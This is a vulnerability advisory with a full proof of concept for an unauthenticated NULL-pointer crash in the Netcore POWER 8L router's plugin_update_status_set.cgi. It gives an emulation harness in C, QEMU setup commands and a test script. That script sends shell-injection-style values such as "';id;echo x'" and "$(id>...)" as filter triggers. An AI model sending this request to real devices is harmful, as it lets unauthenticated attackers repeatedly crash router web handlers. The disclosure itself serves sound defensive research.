# Netcore POWER 8L

- Vendor: Netcore
- Product: POWER 8L
- Firmware Version: V3.0.8.904
- Vulnerability Type: Unauthenticated NULL Pointer Dereference DoS (CWE-476)

## Overview

`plugin_update_status_set.cgi` is a session-exempt (`perm=255`) action. When its `autoupdate` parameter contains filtered special characters, `cgi_check_special_char` causes `get_form_value` to return NULL; the handler passes that result to `strcmp` without validation near `0x42852c`, causing an invalid read in libc. A remote unauthenticated attacker can crash the current CGI child process with a single request.

Reproduction command (QEMU user-mode harness, **not HTTP**):

`CUR_USER_PERM=1 /usr/bin/timeout 8 chroot /tmp/p8lmnt /qemu-mipsel-static /launcher31 /tmp/p8lh/plugin_update_status_set.cgi "autoupdate=';id;echo x'&enable=1"`

The source report's request notation is `GET /cgi-bin/cgitest.cgi  (action=plugin_update_status_set.cgi)  autoupdate=';id;echo x'&enable=1`; the action is supplied as `argv[0]`.

## Vulnerability Details

Trigger chain:

1. The request uses `autoupdate=';id;echo x'&enable=1`.
2. `cgi_check_special_char()` (at `0x4010` in `cgi.so`) uses `strpbrk` to detect special characters such as `<>'"\`; on a hit, `get_form_value` returns NULL.
3. The handler uses the return value without checking, performing a `strcmp` against `"enable"` near `0x42852c`.
4. libc reads a bad pointer and the current CGI child process SIGSEGVs.

```
handler     0x004284ac  (plugin_update_status_set.cgi)
comparison  0x0042852c  -> strcmp(NULL, "enable")   (NULL from filter hit)
faulting pc 0x3fc55d30  (libc strcmp: lbu v1,0(a0)), a0 bad pointer
```

Handler address: `0x004284ac`. The `id` text in the payload is only a filter trigger, not evidence that the command ran.

**Key pitfalls**: ① the `id`/`echo` strings are a `strpbrk` filter trigger — they do NOT mean command execution; the broader 340+ request test produced no command-execution canary; ② the action is passed as `argv[0]` via one `cgitest.cgi` copy per action; ③ the CGI writes its response over fd 31, so a plain chroot+exec shows no response — use `launcher31`; ④ `$ROOT/var/tmp/p8lh` (host) and `/tmp/p8lh` (chroot) must be the same mapped directory; ⑤ the source records `a0` only as a "bad pointer" without a numeric value, so no specific value is claimed here.

## Proof of Concept

Everything needed is below. The harness source, environment setup, filter-test script and attack commands are all reproduced; no external file is required.

### Environment setup (self-contained)

Only operate in a local authorised environment (original lab host `192.168.35.137`, user `iotsec-zone` / `iot`). QEMU user-mode harness: rootfs is the FirmAE scratch/5 image mounted at `/tmp/p8lmnt`; run `chroot /tmp/p8lmnt /qemu-mipsel-static /launcher31 /tmp/p8lh/<action>.cgi '<query>'`.

`launcher31` is the harness that runs a CGI with its response fd on fd 31 and echoes it to stdout. Its original binary is not preserved, but its behaviour (`pipe` → `dup2(fd31)` → `execv`) is fully reproducible with this equivalent C source:

```c
/* launcher31.c - minimal CGI harness: run a CGI with its response fd on fd 31.
 * Equivalent reconstruction of the observed harness behaviour.
 * Compile: gcc -O2 -o launcher31 launcher31.c
 * Install the resulting binary as /launcher31 inside the rootfs.
 */
#include <unistd.h>
#include <stdlib.h>
#include <stdio.h>
#include <sys/wait.h>

int main(int argc, char **argv) {
    int p[2];
    if (argc < 2) { fprintf(stderr, "usage: %s <cgi> [query]\n", argv[0]); return 2; }
    if (pipe(p)) { perror("pipe"); return 2; }
    pid_t pid = fork();
    if (pid == 0) {
        close(p[0]);
        if (dup2(p[1], 31) < 0) { perror("dup2"); _exit(127); }
        close(p[1]);
        char *cargv[] = { argv[1], (argc > 2 ? argv[2] : NULL), NULL };
        execv(argv[1], cargv);
        perror("execv"); _exit(127);
    }
    close(p[1]);
    char buf[8192]; ssize_t n;
    while ((n = read(p[0], buf, sizeof buf)) > 0) fwrite(buf, 1, n, stdout);
    close(p[0]);
    int st; waitpid(pid, &st, 0);
    return 0;
}
```

```bash
gcc -O2 -o launcher31 launcher31.c
cp launcher31 /tmp/p8lmnt/launcher31

ROOT=/tmp/p8lmnt
H=$ROOT/var/tmp/p8lh
mkdir -p "$H"
[ -f "$H/plugin_update_status_set.cgi" ] || cp -f $ROOT/web/cgi-bin/cgitest.cgi "$H/plugin_update_status_set.cgi"
```

System-level Web-stack startup (from the source material's appendix A, if needed):

```bash
sudo qemu-system-mipsel -m 384 -M malta -name p8l \
  -kernel /home/iotsec-zone/Tools/FirmAE/binaries/vmlinux.mipsel.4 \
  -drive if=ide,format=raw,file=/home/iotsec-zone/Tools/FirmAE/scratch/5/image.raw \
  -append "root=/dev/sda1 console=ttyS0 nandsim.parts=64,64,64,64,64,64,64,64,64,64 rdinit=/firmadyne/preInit.sh rw debug ignore_loglevel print-fatal-signals=1 FIRMAE_NET=true FIRMAE_NVRAM=true FIRMAE_KERNEL=true FIRMAE_ETC=true user_debug=0 firmadyne.syscall=1" \
  -serial file:/var/tmp/p8l.serial.log -serial unix:/tmp/qemu.p8l.S1,server,nowait \
  -monitor unix:/tmp/qemu.p8l,server,nowait -display none \
  -device e1000,netdev=net0 -netdev tap,id=net0,ifname=tap5_0,script=no -daemonize
# guest: tap5_0=192.168.0.2/24, br0=192.168.0.1
ip link set eth0 up
brctl addif br0 eth0
/firmadyne/busybox setsid /bin/boa -p /web -f /etc/boa.conf </dev/null >/tmp/boa.out 2>&1 &
```

### Helper script — `pus_test.sh` (full source)

```bash
#!/bin/bash
ROOT=/tmp/p8lmnt
t() {
  out=$(CUR_USER_PERM=1 /usr/bin/timeout 8 chroot $ROOT /qemu-mipsel-static /launcher31 /tmp/p8lh/plugin_update_status_set.cgi "$1" 2>&1)
  if echo "$out" | grep -q "signal 11"; then r=SEGV; else r=ok; fi
  echo "[$r] $1"
}
t 'autoupdate=1&enable=1'
t 'autoupdate=$(id)&enable=1'
t 'autoupdate=1&enable=$(id)'
t 'autoupdate=$(id>/tmp/p8lh/poc_x)&enable=$(id>/tmp/p8lh/poc_y)'
t "autoupdate=';id;echo x'&enable=1"
t 'autoupdate=`id`&enable=1'
t 'autoupdate=A$BBB&enable=1'
t 'autoupdate=(x)&enable=1'
t 'autoupdate=/tmp/x&enable=1'
```

### Step 1 — trigger the post-filter NULL dereference

```bash
ROOT=/tmp/p8lmnt
H=$ROOT/var/tmp/p8lh
[ -f "$H/plugin_update_status_set.cgi" ] || cp -f $ROOT/web/cgi-bin/cgitest.cgi "$H/plugin_update_status_set.cgi"
CUR_USER_PERM=1 /usr/bin/timeout 8 chroot $ROOT /qemu-mipsel-static /launcher31 /tmp/p8lh/plugin_update_status_set.cgi "autoupdate=';id;echo x'&enable=1"
```

Expected: the current CGI process SIGSEGVs and the connection is reset (`pus_test.sh` detects `signal 11` and prints `[SEGV] <query>`; otherwise `[ok] <query>`).

### Step 2 — confirm the fault site with gdb

```bash
bash pus_test.sh                       # enumerate filter-trigger payloads
# then attach gdb to the crashing action and inspect registers
```

```text
plugin_update_status_set.cgi: pc=0x3fc55d30 (libc strcmp: lbu v1,0(a0)), ra=0x428534, a0 bad pointer
```

Expected: faulting PC `0x3fc55d30` in libc `strcmp`, return address `0x428534` matching the handler call site `0x42852c`; the source only describes `a0` as a bad pointer without a numeric value, so no specific value is claimed.

## Impact

An unauthenticated attacker can repeatedly terminate CGI child processes, causing limited denial of service. Boa forks per request; the evidence does not show a main-service crash, PC control, or command execution. The `id` in the payload is a filter trigger, not command execution; the broader 340+ request test produced no command-execution canary. CVSS 3.1 vector `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L`, suggested score **5.3 (Medium)**.

## Reproduction Result

Dynamic QEMU user-mode reproduction with gdb:

```
plugin_update_status_set.cgi: pc=0x3fc55d30 (libc strcmp: lbu v1,0(a0)), ra=0x428534, a0 bad pointer
```

- Handler call site: `0x42852c`; return address: `0x428534`.
- Faulting PC: `0x3fc55d30` in libc `strcmp`.
- The source records `a0` only as a bad pointer; no numeric value is asserted.
- Original comparison material: `pus_test.sh`. The full RCE test produced no canary, so this finding is reported as DoS only.
- No complete HTTP response body was preserved in the source material. Only local authorised emulation was used; no real device or online service was contacted.
